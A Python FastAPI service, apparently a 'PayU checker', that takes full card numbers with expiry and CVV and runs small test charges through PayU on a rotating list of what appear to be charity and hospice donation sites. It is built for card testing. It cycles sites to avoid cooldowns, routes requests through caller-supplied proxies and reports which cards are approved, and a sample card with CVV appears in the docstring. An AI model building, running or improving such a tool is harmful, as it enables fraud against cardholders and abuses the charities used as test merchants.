
"""
PayU checker API — FastAPI endpoint.

Usage:
    GET /payu?amount=1&cc=4001679034804536|01|2029|629&proxy=user:pass@host:port

Response (sanitized — merchant site + internal identifiers never exposed):
    {
      "cc": "4001679034804536|01|2029|629",
      "response_code": "INSUFFICIENT_FUNDS",
      "response": "APPROVED",
      "real_response": "CARD_INSUFFICIENT_FUNDS",
      "amount": "1.00",
      "currency": "USD",
      "gateway": "PayU"
    }
"""
from __future__ import annotations

import os

from fastapi import FastAPI, Query
from fastapi.responses import JSONResponse

from payu import run_payu_check, PayuResult, PAYU_SITES, site_on_cooldown, site_ready, normalize_proxy
import itertools

AUTO_SITES = ["fundacjapelnaciepla", "kociehospicjum", "pomozim", "centaurus"]
_site_cycle = itertools.cycle(AUTO_SITES)

app = FastAPI(title="PayU Checker API")

API_KEY = os.environ.get("PAYU_API_KEY", "ladle")


def _sanitize(res: PayuResult) -> dict:
    """Only the fields the caller needs. Never the merchant/site, JWT, order id."""
    return {
        "cc": res.cc,
        "response_code": res.response_code,
        "response": res.response,
        "real_response": res.real_response,
        "amount": res.amount,
        "currency": res.currency,
        "gateway": res.gateway,
    }


def _pick_auto_site(tried: set[str]) -> str | None:
    for _ in range(len(AUTO_SITES)):
        cand = next(_site_cycle)
        if cand not in tried and not site_on_cooldown(cand) and site_ready(cand):
            return cand
    for _ in range(len(AUTO_SITES)):
        cand = next(_site_cycle)
        if cand not in tried:
            return cand
    return None


@app.get("/payu")
async def payu(
    amount: str = Query(default="1"),
    cc: str = Query(default=""),
    proxy: str = Query(default=""),
    key: str = Query(default=""),
    site: str = Query(default="auto"),
):
    if key != API_KEY:
        return JSONResponse({"error": "invalid or missing API key"}, status_code=401)
    if not cc:
        return JSONResponse({"error": "missing cc"}, status_code=400)

    proxy_url = normalize_proxy(proxy)

    if site != "auto" and site not in PAYU_SITES:
        return JSONResponse({"error": f"unknown site: {site}"}, status_code=400)

    max_attempts = 4 if site == "auto" else 1
    tried: set[str] = set()
    last_exc: Exception | None = None

    for _ in range(max_attempts):
        chosen = _pick_auto_site(tried) if site == "auto" else site
        if chosen is None:
            break
        tried.add(chosen)
        try:
            res = await run_payu_check(amount, cc, proxy_url, site=chosen)
            return JSONResponse(_sanitize(res))
        except Exception as e:
            last_exc = e
            msg = str(e) or ""
            low = msg.lower()
            import logging
            logging.getLogger("payu").error("check failed [%s] for %s: %s", chosen, cc[:6], msg[:200])
            if any(k in low for k in ("proxy", "curl", "timed out", "timeout", "connect", "resolve", "tunnel", "refused")):
                break
            if "invalid card format" in low:
                break

    msg = str(last_exc) if last_exc else ""
    low = msg.lower()
    if any(k in low for k in ("proxy", "curl", "timed out", "timeout", "connect", "resolve", "tunnel", "refused")):
        code = "PROXY_ERROR"
    elif any(k in low for k in ("create order", "order fetch", "tokenize", "payment submit", "status fetch", "threeds")):
        code = "GATEWAY_ERROR"
    elif "invalid card format" in low:
        code = "INVALID_CARD"
    else:
        code = "ERROR"
    return JSONResponse({
        "cc": cc,
        "response_code": code,
        "response": "ERROR",
        "real_response": "ERROR",
        "amount": "0.00",
        "currency": "USD",
        "gateway": "PayU",
    })


@app.get("/")
async def root():
    return {"ok": True, "api": "payu"}


if __name__ == '__main__':
    import uvicorn
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument('--port', type=int, default=9200)
    ap.add_argument('--host', default='0.0.0.0')
    args = ap.parse_args()
    print(f"\n  FastAPI server: http://{args.host}:{args.port}\n")
    uvicorn.run(app, host=args.host, port=args.port, workers=1)
